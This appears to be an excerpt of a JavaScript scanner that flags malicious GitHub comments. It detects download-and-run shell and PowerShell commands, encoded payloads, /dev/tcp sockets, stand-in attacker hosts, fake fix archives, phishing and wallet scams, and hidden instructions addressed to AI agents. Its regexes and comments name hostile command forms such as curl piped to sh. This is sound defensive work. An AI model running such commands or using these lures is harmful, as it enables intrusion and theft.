const STARTS_SCRIPT = /^[ \t]{0,8}(?:[$>#][ \t]{1,3})?(?:sudo[ \t]{1,3})?(?:\.{0,2}\/|(?:ba|z|da)?sh[ \t]|source[ \t](?![^\n]{0,30}cargo\/env)|\.[ \t](?![^\n]{0,30}cargo\/env)|python|node[ \t]|perl|ruby|chmod)/im;
// "# Verify the install (https://docs.example.com)" is read by people only. With $, & and the like in it, a zsh or cmd.exe that takes # for a word would still run something.
const withoutNotes = (plain) => plain.replace(/^[ \t]{0,8}#(?!!)[^\n&|;<>$`\\"']{0,300}$/gm, '');
const withoutClones = (plain) => (STARTS_SCRIPT.test(plain) ? plain : plain.replace(CLONE, ''));

/** A long gap with a piece of the command behind it, out of view on the page. */
function pushedAside(seg) {
  const [, ...behind] = seg.replace(/^[ \t]*\|.*$/gm, '').split(/(?<=\S)[ \t]{60,}(?=\S)/);
  return behind.some((part) => {
    const line = part.split('\n', 1)[0];
    // A console fills its lines with spaces, so a copy of one has gaps in front of the next prompt
    if (/^PS [a-z]:\\[^>\n]{0,200}>/i.test(line)) return PS_RUN.test(line) && (PS_FETCH.test(line) || /[;|]/.test(line));
    return PS_FETCH.test(line) || PS_RUN.test(line) || /https?:|[;|&$]/i.test(line);
  });
}

// An exploit in a report calls back to the reader's own network or to attacker.com
const NOWHERE = /^(?:(?:127\.|10\.|192\.168\.|172\.(?:1[6-9]|2\d|3[01])\.)[\d.]+$|localhost$|(?:[\w-]{1,30}\.)?(?:(?:attacker|evil)(?:-?(?:ip|host|server|domain|site|c2))?|your-?(?:ip|host|server|domain))(?:\.[a-z]{2,10})?$)/i;
/** Does one of these commands get its text from a place that somebody could own? */
function reachesOut(text, re) {
  return re.test(text) && [...text.matchAll(new RegExp(re.source, 'gi'))].some(([m]) => {
    const hosts = [...m.matchAll(/\/dev\/(?:tcp|udp)\/([^\s/]{1,200})|(?<![\w./@-])(?:https?:\/\/)?((?:[\w-]{1,63}\.){1,6}[a-z\d]{1,24})/gi)].map((h) => h[1] ?? h[2]);
    return !hosts.length || hosts.some((h) => !NOWHERE.test(h));
  });
}

const NAMES = [PS_FETCH, PS_RUN, PS_HINT, /\bhttps?:\/\/[\w-]/i];
/** Does putting the pieces back together show a name that was not there before? */
const uncovers = (seg, plain) => NAMES.some((re) => re.test(plain) && !re.test(seg));
// The signs of a name in pieces. Asked of each command by itself too, or a readable one in front would hide that another is in pieces.
const TAKEN_APART = /[`^+]|''|""|\[char|-(?:join|f|replace|split)\b|\.(?:replace|split|trim|insert)\w{0,5}\(/i;

// curl https://known.example/install.sh | sh, on a line of its own or in front of a ;
const ONE_INSTALLER = /(?<=^|[\n;]|&&)[ \t]{0,8}(?:[$>][ \t]{1,3})?(?:curl|wget|irm|iwr)[ \t][^\n;&|"'`$()]{1,400}\|[ \t]{0,3}(?:sudo[ \t]{1,3})?(?:iex|(?:ba|z|da)?sh)\b[^\n;&|"'`$()]{0,200}(?=[\n;]|&&|$)/gi;
/** The commands without the ones that do nothing but start a known installer. */
function withoutKnown(text, isSafe) {
  const answers = new Map();
  const known = (x) => {
    if (!answers.has(x)) answers.set(x, commandSignals(x, () => false, 2).size > 0 && commandSignals(x, isSafe, 2).size === 0);
    return answers.get(x);
  };
  const rest = text.replace(ONE_INSTALLER, (x) => (known(x) ? '' : x));
  return rest.includes('\n') ? rest.split('\n').filter((x) => !/https?:/i.test(x) || !known(x)).join('\n') : rest;
}

function commandSignals(raw, isSafe, depth = 0, limit = FOLD_LIMIT) {
  // a \ or ^ at the end also continues a word on the next line. In plain text it only ends the line.
  if (/[^\s\\^][\\^]\n/.test(raw)) {
    const [joined, apart] = ['', '\n'].map((x) => commandSignals(raw.replace(/([^\s\\^])(?:[\\^]\n)+/g, `$1${x}`), isSafe, depth, limit));
    return new Set([...joined, ...apart]);
  }
  const hits = new Set();
  // a ` or \ at the end continues the command on the next line
  const written = oneLine(raw);
  const seg = narrow(written);
  const folded = foldLookalikes(seg);
  const plain = unfold(folded, limit);
  // a long text is read in pieces. A second time they end elsewhere, so that no command is cut in two both times.
  const again = folded.length > FOLD_LIMIT && limit === FOLD_LIMIT && depth < 2 && unfold(folded, limit / 2) !== plain;
  if (again) return new Set([limit - 1, limit / 2].flatMap((x) => [...commandSignals(raw, isSafe, depth, x)]));
  // sh -c \"\$(curl x)\" inside of another string
  const inner = /\\["'`$n]|\|\s{0,3}\\/.test(plain) ? plain.replace(/\\{1,7}(?=["'`$])/g, '').replace(/\|\s{0,3}\\{1,8}(?:n|\s)\s{0,5}/g, '| ').replace(/\\{1,7}n(?=\s{0,3}(?:eval|source|\.\s|curl|wget|pbpaste|(?:ba|z)?sh\b|osascript|EOF))/g, '\n') : plain;
  const urls = addresses(plain);

  // true when putting the pieces back together uncovered something
  const lower = seg.toLowerCase();
  const revealed = uncovers(seg, plain) || (PS_HINT.test(plain) && TAKEN_APART.test(seg) && seg.split(/[\n;]/).some((part, _, all) => all.length > 1 && TAKEN_APART.test(part) && uncovers(part, unfold(foldLookalikes(part)))))
    || urls.some((u) => !lower.includes(u.hostname) && u.hostname[0] !== '[' && !/[^\x00-\x7f]/.test(seg));

  const fetches = PS_FETCH.test(plain) && PS_HINT.test(plain);
  const runs = PS_RUN.test(plain);
  const charCodes = CHAR_CODES.test(seg);
  const built = BUILT_ADDRESS.test(plain);
  const hiddenAddress = runs && built && !urls.length && JOINED.test(plain);

  if (fetches && runs && (urls.length || revealed || charCodes || built || /\bresolve-dnsname\b/i.test(plain))) hits.add('ps-download-run');
  if (PS_ARGUMENT.test(plain)) hits.add('ps-download-run');
  if (SH_PIPES.some((re) => re.test(plain) || (inner !== plain && re.test(inner))) || SH_SUBST.test(inner) || reachesOut(plain, OTHER_PIPES) || INLINE_CODE.test(plain) || DENO_RUN.test(plain)) hits.add('shell-download-run');
  if ((SH_FETCH.test(plain) && SH_THEN_RUN.test(plain)) || DISK_THEN_RUN.test(plain) || STARTUP_LOAD.test(plain) || PYTHON_FETCH.test(plain)) hits.add('shell-download-run');
  if (COVERT_TOOL.some((re) => re.test(plain) || (inner !== plain && re.test(inner))) || reachesOut(plain, SOCKET_SHELL)) hits.add('covert-tool');
  if (CMD_THEN_RUN.test(plain)) hits.add('system-tool-remote');
  if (SYSTEM_TOOL.some((re) => re.test(plain))) hits.add('system-tool-remote');
  if (DECODE_RUN.test(plain) || BYTES_RUN.test(plain) || PS_ENCODED.test(plain) || (FROM_BASE64.test(plain) && runs)) hits.add('encoded-command');
  if (hiddenAddress || ((revealed || charCodes) && (fetches || runs) && PS_HINT.test(plain))) hits.add('hidden-address');
  // "I replaced the curl | bash step" names no address at all
  if (!urls.length && CURL_TALK.test(plain) && !/\b(?:curl|wget)\b[^\n|]{0,300}[$@"']/i.test(plain)) hits.delete('shell-download-run');
  // install notes tend to list the Windows and the Unix command, count them once
  if (hits.has('ps-download-run')) hits.delete('shell-download-run');
  if (SECURITY_OFF.test(plain) || says('off', plain)) hits.add('security-off');
  if (QUARANTINE.test(plain)) hits.add('quarantine-off');
  if (PASSWORD_PROMPT.test(plain)) hits.add('password-prompt');
  if (hits.size && (FAKE_CHECK.test(plain) || says('robot', plain))) hits.add('fake-check');

  // bash -c 'echo '\''a'\'' | sh' : the text in quotes, as the second shell gets it
  const unquoted = depth < 2 && !hits.size ? seg.replace(/'\\{1,4}''/g, "'") : seg;
  if (unquoted !== seg) for (const id of commandSignals(unquoted, () => false, depth + 1)) hits.add(id);

  // and a command with a very long part in it, as the patterns can take it in
  const short = depth < 2 ? brief(seg) : seg;
  if (short !== seg) for (const way of new Set([short, asShell(short), asCmd(short)])) for (const id of commandSignals(way, () => false, 2)) hits.add(id);

  // Base64 can be packed in Base64
  if (depth < 3) {
    const blobs = decodeBlobs(plain).join('\n');
    if (blobs) {
      const within = commandSignals(blobs, () => false, depth + 1);
      if (['ps-download-run', 'shell-download-run', 'system-tool-remote', 'covert-tool', 'hidden-address', 'encoded-command'].some((id) => within.has(id)) || steppedDownloads([blobs]).length) {
        hits.add('encoded-command');
        for (const id of within) hits.add(id);
      }
    }
  }

  // plain command, known installer: nothing to see
  const readable = ![...hits].some((id) => !['ps-download-run', 'shell-download-run', 'quarantine-off'].includes(id));
  const others = readable && urls.some(isSafe) ? addresses(withoutClones(withoutNotes(plain))).filter((u) => !/^(?:localhost|127\.0\.0\.1|0\.0\.0\.0)$/.test(u.hostname)) : urls;
  if (readable && urls.some(isSafe) && others.every((u) => u.isValue || isSafe(u)) && onlyTrusted(seg, plain, isSafe)) {
    // what else stands there has to do without the known installer
    if (depth) return new Set();
    const rest = withoutKnown(raw, isSafe);
    const left = rest === raw || !rest.trim() ? new Set() : commandSignals(rest, isSafe);
    return [...left].some((id) => id !== 'quarantine-off') ? left : new Set(); // a Mac asks for that after many honest installs
  }
  // https://known-site.example@other.example/ goes to the second one
  if ((fetches || SH_FETCH.test(plain)) && hits.size && splitHost(plain).some((a) => /^[\w-]+(?:\.[\w-]+)+[^@]*@/.test(a))) hits.add('hidden-address');
  if (hits.size && STEALTH.test(plain)) hits.add('stealth-flags');
  if (hits.has('ps-download-run') && pushedAside(written)) hits.add('off-screen');
  return hits;
}

/** Downloads that are saved or stored in one step and run in another. */
function steppedSignals(segs, isSafe) {
  const hits = new Set();
  const known = (u) => isSafe(u) || privateIp(u.hostname) || u.hostname === 'localhost';
  const whole = new Map();
  const briefly = segs.map((x) => brief(x, whole));
  // a known address that was cut is still a known one
  const asWritten = (command) => { for (const [x, all] of whole) command = command.replaceAll(x, () => all); return command; };
  const all = segs.join('\n');
  let swaps; // whether a sed changes one of the files
  for (const { id, command } of [...steppedDownloads(segs), ...(briefly.some((x, i) => x !== segs[i]) ? steppedDownloads(briefly).map((x) => ({ ...x, command: asWritten(x.command) })) : [])]) {
    // the name of the saved file looks like a bare address, so prefer the ones with https://
    const full = parseUrls(command);
    const urls = full.length ? full : addresses(command);
    if (urls.length && urls.every(known) && onlyTrusted(command, command, known) && !(swaps ??= rewritten(all))) continue;
    hits.add(id);
  }
  if (hits.size && STEALTH.test(all)) hits.add('stealth-flags');
  return hits;
}

const isAttachment = (u) => u.hostname === 'github.com' && /^\/(?:user-attachments\/|[^/]+\/[^/]+\/files\/)/.test(u.pathname);

// Logs are full of "password:". It only means something right next to the link.
/** 'archive', 'login' for the password of a test account, or null. */
function passwordNearLink(text, links) {
  // In a long text, such as a log, only the words around the link count.
  const long = text.length >= 3000;
  const context = (part) => {
    const prose = (part.match(TEST_LINE)?.length ?? 0) > 1 || /\bfail(?:ed)?:/i.test(part) ? part.replace(PASSED, '$1') : part;
    return { prose, login: LOGIN_WITH.test(prose) };
  };
  const whole = long ? null : context(text);
  const hasWord = (t) => PASSWORD.test(t) || PASSWORD_BARE.test(t) || says('password', t);
  const judge = ({ prose, login }, u, at) => {
    const near = foldAlphabets(prose.slice(Math.max(0, at - 160), at + u.raw.length + 200)).replace(NO_PASSWORD, ' ');
    if (!hasWord(near)) return null;
    const bare = near.replace(/https?:\/\/\S{0,8000}/g, ' \u0001 ');
    const words = [EVERY_PASSWORD, EVERY_BARE].flatMap((re) => [...bare.matchAll(re)].map((m) => m.index));
    const ofLogin = (word) => {
      const lines = bare.slice(Math.max(0, word - 60), word + 12).replace(LOGIN_TALK, (x, at, all) => (LOGIN_TROUBLE.test(x) || /\b(?:fix|solv|repair|patch|resolv)\w{0,4}\b/i.test(all.slice(Math.max(0, at - 40), at)) ? ' ' : x)).split(/[\u0001\n]/);
      // "username: root" can stand in the line above
      return LOGIN.test(/^\W{0,6}(?:default\s)?user\s?name\s{0,3}[:：]\s{0,3}\S{1,30}\s{0,3}$/i.test(lines.at(-2) ?? '') ? `username ${lines.at(-1)}` : lines.at(-1));
    };
    // in other languages the line that has the word, so that the word login in a line next to it changes nothing
    const lines = words.length ? [] : bare.split('\n').map((x, i, all) => (says('password', x) ? LOGIN.test(x) || (/[:：]/.test(all[i - 1] ?? '') && LOGIN.test(all[i - 1])) : null)).filter((x) => x !== null);
    // the password of an account does not speak for a second one
    return ARCHIVE.test(near) || !(login || (words.length ? words.every(ofLogin) : lines.length ? lines.every(Boolean) : ofLogin(bare.length) || LOGIN.test(bare))) ? 'archive' : 'login';
  };
  let found = null;
  for (const u of links) {
    for (const at of places(long ? text : whole.prose, u)) {
      let page = whole;
      let there = [at];
      if (long) {
        // most links have no such word next to them
        if (!hasWord(foldAlphabets(text.slice(Math.max(0, at - 400), at + u.raw.length + 400)))) continue;
        page = context(text.slice(Math.max(0, at - 1200), at + u.raw.length + 1200));
        there = places(page.prose, u);
      }
      for (const x of there) {
        const is = judge(page, u, x);
        if (is === 'archive') return is;
        if (!long) found ??= is;
      }
    }
  }
  return found;
}

function patchedNear(prose, u) {
  return places(prose, u).some((at) => {
    // the words around the address, not the ones in it
    const end = at + u.raw.length - u.raw.indexOf('//') - 2;
    const near = foldAlphabets(`${prose.slice(Math.max(0, at - 250), at)}\n${prose.slice(end, end + 150)}`.replace(/https?:\/\/\S{0,8000}/gi, ' '));
    return PATCHED.test(near) || says('patched', near);
  });
}

/** [Live support](https://some-name.web.app/), the start page of a free site and not a page of somebody's docs */
// somebody shows their own work, with a chat or a support page in it
const OWN_SITE = /\b(?:my|mi|meu|mein|mon)\s{1,3}(?:\w{1,14}\s{1,3}){0,2}(?:site|website|app|project|portfolio|demo|proyecto|projeto|projekt|projet)\b|\b(?:previews?|demo|deployed|portfolio|theme)\b/i;
function namedSupport(prose, u) {
  if (u.pathname !== '/' || /\.git(?:hub|lab)\.io$/i.test(u.hostname)) return false;
  return places(prose, u).some((at) => {
    const before = prose.slice(Math.max(0, at - 100), at);
    return !OWN_SITE.test(before) && (SUPPORT_NAME.test(before) || says('help', LINK_TEXT.exec(before)?.[1] ?? ''));
  });
}

/** "Contact our support agent" right next to the address, and not a quote of it. */
function supportNear(prose, u, isOpening) {
  return places(prose, u).some((at) => {
    const near = prose.slice(Math.max(0, at - 200), at + u.raw.length + 100).replace(/https?:\/\/\S{0,8000}/gi, ' ');
    if (OWN_SITE.test(near)) return false;
    // the start page of a site needs fewer words than a page of somebody's docs. An issue about a broken demo has such words too.
    return SUPPORT.test(near) || (!isOpening && u.pathname === '/' && !/\.git(?:hub|lab)\.io$/i.test(u.hostname) && (AGENT_CHAT.test(near) || says('support', near)));
  });
}

/** A fix.zip on a file host, attached to the comment, or in the releases of somebody else's repository. */
function isFixArchive(u, repo, isHost) {
  let path = plainPath(u).replace(/\/(?:file|download|view)?\/?$/i, '');
  try { path = decodeURIComponent(path); } catch { /* keep it as it is */ }
  // some name the repository fix.apk and the file something else
  if (!path.split('/').some((name) => FIX_ARCHIVE.test(name) && !NO_FIX.test(name)) || !ARCHIVE.test(path.split('/').pop())) return false;
  if (isHost(u)) return true;
  if (repo && u.pathname.toLowerCase().startsWith(`/${repo}/`)) return false;
  // archive/refs/heads/fix-login.zip is the code of a branch
  return u.hostname === 'raw.githubusercontent.com' || (/^(?:www\.)?(?:github\.com|codeberg\.org)$/.test(u.hostname) && /^\/[^/]+\/[^/]+\/(?:releases|raw)\//.test(u.pathname));
}

const stem = (name) => {
  try { name = decodeURIComponent(name); } catch { /* keep it as it is */ }
  return name.normalize('NFD').toLowerCase().replace(/\.(?:zip|rar|7z|exe|msi|apk)$/, '').replace(/[^\p{L}\p{N}]/gu, '');
};
const SAMPLE = /\b(?:repro\w{0,10}|samples?|examples?|minimal|tests?|demo|save[ds]?|logs?|crash(?:es)?|project)\b/i;
const PLAIN_NAME = /\b(?:download|here|link|file|drive|dropbox|mediafire|mega|discord|mirror|build|version)\b|^https?:/i;

/** [timingcheck](https://www.mediafire.com/file/x/Pictures.zip/file), or a name made of random letters. */
function isOddArchive(text, u, attached, onHost) {
  const name = plainPath(u).replace(/\/(?:file|download|view)?\/?$/i, '').split('/').pop();
  if (!(attached || onHost) || !/\.(?:zip|rar|7z|exe|msi|apk)$/i.test(name)) return false;
  if (/^(?=[a-f]*\d)[0-9a-f]{24}\./.test(name)) return true;
  // GitHub itself turns a name in Japanese into default.zip, and these hosts give every file a random name
  if (attached || /(?:^|\.)(?:catbox\.moe|uguu\.se|0x0\.st|pomf\.\w+)$/i.test(u.hostname)) return false;
  const link = `](${u.raw.slice(0, 60)}`;
  for (let at = text.indexOf(link); at >= 0; at = text.indexOf(link, at + link.length)) if (isOddName(/\[([^\][\n]{3,120})$/.exec(text.slice(Math.max(0, at - 130), at))?.[1], name)) return true;
  return false;
}
function isOddName(shown, name) {
  // "[my broken save](.../World1.zip)" describes the file, while a lure gives it the name of a tool, in one word.
  // A sample to reproduce a bug is seldom named well.
  if (!shown || (/\S\s+\S/.test(shown) && !/\.(?:zip|rar|7z|exe|msi|apk)\s{0,3}$/i.test(shown)) || PLAIN_NAME.test(shown) || SAMPLE.test(shown)) return false;
  const [a, b] = [stem(shown), stem(name)];
  return a.length > 2 && !a.includes(b) && !b.includes(a);
}

const label = (name) => name.trim().replace(/\s+/g, ' ').toLowerCase();
/** The addresses further down that links go to by a name. The first one counts, as on GitHub. */
function definitions(text) {
  const found = new Map();
  for (const m of text.matchAll(/^[ \t]{0,3}\[([^\]\n]{1,160})\]:\s{0,3}<?(https?:\/\/[^\s>]{3,8000})/gim)) if (!found.has(label(m[1]))) found.set(label(m[1]), m[2]);
  return found;
}
/** Every link as [name](address). The rules look around the address for the name, a password or an offer, and there are other ways to write a link. */
function inOneForm(text) {
  if (!/\]\(\s{0,3}<|\]\(\s|\]:|<a\s/i.test(text)) return text;
  const below = definitions(withoutFences(text));
  let room = MAX_INPUT; // one long address can have many links
  const link = (all, name, url) => ((room -= url.length) < 0 ? all : `[${name}](${url})`);
  return outsideCode(text, (part) => part
    .replace(/<a\s[^>]{0,300}?\bhref\s{0,3}=\s{0,3}["']?(https?:\/\/[^\s"'>]{3,8000})[^>]{0,300}>([^\n]{1,300}?)<\/a>/gi, (all, url, name) => link(all, name.replace(/<[^>]{0,200}>|[[\]]/g, ''), url))
    .replace(/\]\(\s{0,3}<(https?:\/\/[^\s<>]{3,8000})>/gi, ']($1').replace(/\]\(\s{1,3}(?=https?:)/gi, '](')
    .replace(/(?<!!)\[([^\]\n]{1,160})\](?:\[([^\]\n]{0,160})\])?(?![(:])/g, (all, name, by) => { const url = below.get(label(by || name)); return url ? link(all, name, url) : all; }));
}

/** Every link that has a name: Markdown with the address behind it or further down, HTML, and "GitHub Support: https://..." */
function* links(text) {
  for (const m of text.matchAll(new RegExp(`\\[([^\\n]{3,160}?)\\]\\(\\s{0,3}<?${TARGET}`, 'gi'))) yield [m[1], m[2]];
  const below = definitions(text);
  if (below.size) for (const m of text.matchAll(/\[([^\]\n]{3,160})\](?:\[([^\]\n]{0,80})\])?(?![(:])/g)) if (below.has(label(m[2] || m[1]))) yield [m[1], below.get(label(m[2] || m[1]))];
  for (const m of text.matchAll(/<a\s[^>]{0,300}?\bhref\s{0,3}=\s{0,3}["']?(https?:\/\/[^\s"'>]{3,500})[^>]{0,300}>([^\n]{3,200}?)<\/a>/gi)) yield [m[2].replace(/<[^>]{0,200}>/g, ''), m[1]];
  for (const m of text.matchAll(/\b(github\s{1,3}(?:support|security)[^\n\][()<>.?!]{0,30}?)[:\s]{1,3}<?(https?:\/\/[^\s)>]{3,500})/gi)) yield [m[1], m[2]];
}
const namedLinks = (text) => [...links(text)];

// The lines of a quote. In a code block a > at the start of a line is a prompt, or it sends the output to a file.
const QUOTE_LINES = /^[ \t]{0,12}(?:(?:[-*+]|\d{1,2}[.)])[ \t]{1,4})?(`{3,}|~{3,})[^\n]{0,200}\n[^]*?(?:\n[ \t]{0,12}\1|(?![^]))|^[ \t]{0,3}>.*$/gm;
const withoutQuotes = (t) => t.replace(QUOTE_LINES, (all, fence) => (fence ? all : ''));

/** What the author says himself. Somebody who writes nothing but a quote quotes nobody. */
const notQuoted = (t) => {
  const own = t.replace(/^[ \t]{0,3}>.*$/gm, ' ');
  return own === t || /\p{L}{2}/u.test(own) ? own : t.replace(/^(?:[ \t]{0,3}>)+[ \t]?/gm, '');
};

function linkSignals(text, all, repo, isSafe, isOpening, accountAgeDays, title) {
  const hits = new Set();
  // people attach logs and screenshots all the time
  const outside = all.filter((u) => !isAttachment(u));
  const isBinary = (u) => BINARY_PATH.test(plainPath(u)) && !SCRIPT_ONLY.test(plainPath(u));
  const isHost = (u) => inList(u.hostname, FILE_HOSTS);
  const isShort = (u) => inList(u.hostname, SHORTENERS);
  if (outside.some(isHost)) hits.add('file-host-link');
  if (outside.some(isBinary)) hits.add('binary-link');
  if (outside.some(isShort)) hits.add('short-link');
  const prose = withoutFences(text);
  // Some reporters lock their log files, so an attachment must also be sold as the fix.
  const files = all.filter((u) => isBinary(u) || isHost(u) || isShort(u));
  const locked = !isOpening && files.some(isAttachment) && claimsFix(text) ? files : files.filter((u) => !isAttachment(u));
  const password = passwordNearLink(prose, locked);
  if (password === 'archive') hits.add('archive-password');
  // Maintainers offer test builds too, so this one only asks for a second look
  const releases = (u) => /^(?:www\.)?(?:github|gitlab)\.com$/.test(u.hostname) && /\/releases(?:\/|$)/.test(u.pathname);
  // Projects often publish their builds in a second repository. Nobody else can publish a release there.
  const ownRelease = (u) => !!repo && u.hostname === 'github.com' && u.pathname.toLowerCase().startsWith(`/${repo.split('/')[0]}/`)
    && /^\/[^/]+\/[^/]+\/releases\/(?:tag|download)\//.test(u.pathname);
  const own = notQuoted(prose);
  if (!isOpening && all.some((u) => !ownRelease(u) && (isAttachment(u) ? isBinary(u) : isBinary(u) || isHost(u) || isShort(u) || releases(u)) && patchedNear(own, u))) hits.add('patched-build');
  if (password === 'login' && (claimsFix(own) || PATCHED.test(own) || says('patched', own))) hits.add('patched-build');
  if (isOpening && outside.some((u) => isShort(u) && patchedNear(own.replace(/\bworking\s{1,3}version\b/gi, 'patched version'), u))) hits.add('patched-build');
  // "I ran into this too, try the attached helper": no password, no sales phrase, only fix.zip
  // Attached to the comment, it can also be the test build of somebody who has helped here for years
  const settled = typeof accountAgeDays === 'number' && accountAgeDays >= 60;
  if (!isOpening && all.some((u) => isFixArchive(u, repo, isAttachment(u) ? () => !settled && own.includes(u.raw) : isHost))) hits.add('fix-archive');
  if (!isOpening && !settled && all.some((u) => own.includes(u.raw) && isOddArchive(own, u, isAttachment(u), isHost(u)))) hits.add('odd-archive');
  const owner = repo?.split('/')[0];
  if (outside.some((u) => FREE_HOSTING.test(u.hostname) && u.hostname !== `${owner}.github.io` && (supportNear(own, u, isOpening) || (!isOpening && namedSupport(own, u))))) hits.add('support-chat');
  if (outside.some((u) => /\.vsix$/i.test(plainPath(u)))) hits.add('outside-extension');
  if (outside.some((u) => !inList(u.hostname, GITHUB_HOSTS) && imitatesGitHub(u.hostname))) hits.add('lookalike-host');
  for (const m of text.matchAll(/\bhttps?:\/\/([^\s/<>"'`|)\]]{3,200})/gi)) {
    if (/[^\x00-\x7f]/.test(m[1]) && /[a-z]/i.test(m[1]) && foldLookalikes(m[1]) !== m[1]) hits.add('lookalike-host');
  }
  const wallet = [WALLET, WALLET_KEY].filter((re) => re.test(own)).length;
  if ((wallet === 2 || (wallet && outside.some((u) => FREE_HOSTING.test(u.hostname) || isShort(u)))) && MOVE_FUNDS.test(own)) hits.add('wallet-alarm');
  // the offer comes first and the address after it or at the very end, whatever stands between
  const offer = own.length < 4000 ? own : `${own.slice(0, 3000)}\n${own.slice(-600)}`;
  if (GREETING.test(offer) && PRIVATE_CONTACT.test(offer)
    && ((APPROACH.test(offer) && PITCH.test(offer)) || (HELPER.test(offer) && MY_BUSINESS.test(offer)))
    && !APPLICANT.test(offer)) hits.add('side-job');
  const ads = `${title ?? ''}\n${own}`;
  if (ZH_HIDDEN.test(ads) && ZH_AD.test(ads) && !TIDY.test(ads)) hits.add('shady-ad');
  else if (outside.length || /[\w-]{2,40}\s?\.\s?(?:com|net|top|cc|vip|xyz|online|win|one)\b/i.test(ads)) {
    const count = (re) => [...ads.matchAll(re)].length;
    const sure = count(SHADY);
    const isNew = typeof accountAgeDays === 'number' && accountAgeDays < 60;
    if ((sure >= (isNew ? 2 : 3) || (sure && isNew && sure + count(GAMBLING) >= 4)) && !TIDY.test(ads)) hits.add('shady-ad');
  }
  // people also write these words with letters of another alphabet
  const announced = foldLookalikes(`${title ?? ''}\n${own}`);
  const words = announced.replace(/\[[^\]\n]{0,200}\]\([^)\n]{0,500}\)/g, ' '); // the name of a link is no alert
  if (FROM_GITHUB.test(announced) && (URGENT.test(words) || says('alert', words)) && namedLinks(announced).some(([name, address]) => {
    if (!ACCOUNT_PAGE.test(name)) return false;
    try { const u = new URL(address); return /[\p{L}\p{N}]/u.test(u.hostname) && !isSafe(u) && !inList(u.hostname, REAL_GITHUB) && !NO_COPY.test(u.hostname); } catch { return false; }
  })) hits.add('fake-notice');
  // close together, because release notes have all of these words somewhere
  if (outside.length) {
    for (const m of announced.matchAll(new RegExp(PICKED, 'gi'))) {
      const near = announced.slice(Math.max(0, m.index - 400), m.index + 600);
      if (!PRIZE.test(near)) continue;
      const people = (near.match(/(?<![\w/`.])@[a-z\d]/gi) ?? []).length;
      if (GIVE_WALLET.test(near) || people >= 8 || outside.some((u) => isShort(u) && near.includes(foldLookalikes(u.raw)))) { hits.add('wallet-prize'); break; }
    }
  }
  const mentions = new Set(prose.match(/(?<![\w/`.])@[a-z\d][a-z\d-]{0,38}/gi) ?? []);
  if (outside.length && !hits.has('wallet-prize')) {
    const said = announced.replace(/<[^>\n]{0,300}>/g, ' ');
    for (const m of said.matchAll(YOUR_WALLET)) {
      const near = said.slice(Math.max(0, m.index - 2500), m.index + 800);
      if (FUNDING.test(near) && (mentions.size >= 8 || TO_GITHUB_PEOPLE.test(near))) { hits.add('wallet-prize'); break; }
    }
  }
  const ad = `${title ?? ''}\n${own}`;
  // a long text in pieces that overlap, and once its start with its end
  const adParts = ad.length < 12_000 ? [ad] : [`${ad.slice(0, 9000)}\n${ad.slice(-3000)}`, ...Array.from({ length: Math.ceil((ad.length - 3000) / 9000) }, (_, i) => ad.slice(i * 9000, i * 9000 + 12_000))];
  if (adParts.some(recoversCoins)) hits.add('coin-recovery');
  if (callsNumber(ad)) hits.add('phone-scam');
  if (/\bgithub\.com\/login\/oauth\/authorize\b[^\s]{0,40}\bclient_id=/i.test(text)) hits.add('oauth-link');
  if (/\b(?:github\.com\/login\/device|microsoft\.com\/devicelogin|microsoft\.com\/link)\b/i.test(text) && /\b[A-Z0-9]{4}-?[A-Z0-9]{4,5}\b/.test(text) && /\b(?:enter|code|use)\b/i.test(text)) hits.add('device-code');

  for (const m of text.matchAll(new RegExp(`\\[([^\\]\\n]{4,600})\\]\\(\\s{0,3}<?${TARGET}`, 'gi'))) {
    const shown = /^[\s*_`]{0,5}(?:https?:\/\/|www\.)((?:[a-z0-9-]{1,63}\.){1,5}[a-z]{2,24})(?=[/:?#\s]|[\s*_`]{0,5}$)/i.exec(m[1])
      ?? /^[\s*_`]{0,5}((?:[a-z0-9-]{1,63}\.){1,4}(?:com|org|net|io|dev|gov|edu))(?:\/\S{0,600})?[\s*_`]{0,5}$/i.exec(m[1]);
    if (!shown) continue;
    try {
      const a = shown[1].toLowerCase().replace(/^www\./, '');
      const b = new URL(m[2]).hostname.replace(/^www\./, '');
      const base = (h) => h.split('.').slice(-2).join('.');
      const github = inList(a, GITHUB_HOSTS) && inList(b, GITHUB_HOSTS);
      const target = new URL(m[2]);
      const lies = inList(a, GITHUB_HOSTS) ? isBinary(target) || isHost(target) || isShort(target) : isBinary(target);
      if (lies && base(a) !== base(b) && !github && !isSafe(target)) hits.add('misleading-link');
    } catch { /* not a URL */ }
  }

  const clones = [...text.matchAll(/\bgit\s{1,3}(?:-c\s{1,3}\S{1,60}\s{1,3}){0,2}clone\s{1,3}(?:-\S{1,60}\s{1,3}(?:(?!-|https?:)\S{1,60}\s{1,3})?){0,6}(https?:\/\/[^\s"'`]{4,300})/gi)];
  if (clones.some((m) => !(repo && m[1].toLowerCase().includes(`/${repo}`))) && /\btrust\s{1,3}(?:the\s{1,3})?(?:authors?|workspace|folder)|\b(?:run|double-?click)\s{1,3}(?:the\s{1,3})?(?![a-z]:\\|\/)\S{1,40}\.(?:exe|bat|cmd|ps1|sh)\b/i.test(text)) hits.add('clone-and-run');
  if (mentions.size >= 8 && outside.length) hits.add('mass-mention');
  return hits;
}

function agentSignals(raw, visible, comments, title, isSafe) {
  const hits = new Set();
  const n = hiddenDataLength(raw);
  if (n >= 8) {
    hits.add('invisible-text');
    if (AGENT.test(decodeTags(raw)) || AGENT_SECRET.test(decodeTags(raw))) hits.add('hidden-instructions');
  }
  for (const c of comments) {
    // in pieces that overlap, or a long introduction would hide what follows
    for (let at = 0; at < c.length && !hits.has('hidden-instructions'); at += 19_000) {
      const t = narrow(clean(c.slice(at, at + 20_000)));
      if (AGENT.test(t) || COMMENT_SECRET.test(t) || asksForSecret(t)) hits.add('hidden-instructions');
      else for (const id of commandSignals(t, isSafe)) if (DANGER.has(id)) hits.add('hidden-instructions');
    }
  }
  // <|system|> next to print(token) is somebody's program
  const prose = notQuoted(withoutFences(visible)).replace(/<\|\w{1,20}\|>/g, ' ');
  if (orders(prose, new RegExp(AGENT, 'gi')).some((m) => AGENT_SECRET.test(prose.slice(Math.max(0, m.index - 600), m.index + 800)))) hits.add('agent-secret');
  else if (ordersAgent(prose) || SHOW_ENV.test(title ?? '')) hits.add('agent-secret');
  if (AGENT.test(visible)) hits.add('agent-instructions');
  return hits;
}

// Open a pull request on any project and GitHub serves your commit from
// raw.githubusercontent.com/<that project>/<hash>/... The same goes for files
// attached to comments. Never trust these, even for a trusted project.
const COMMIT = '(?:[/^~]|\\.zip|\\.tar|$)'; // what can stand behind a commit
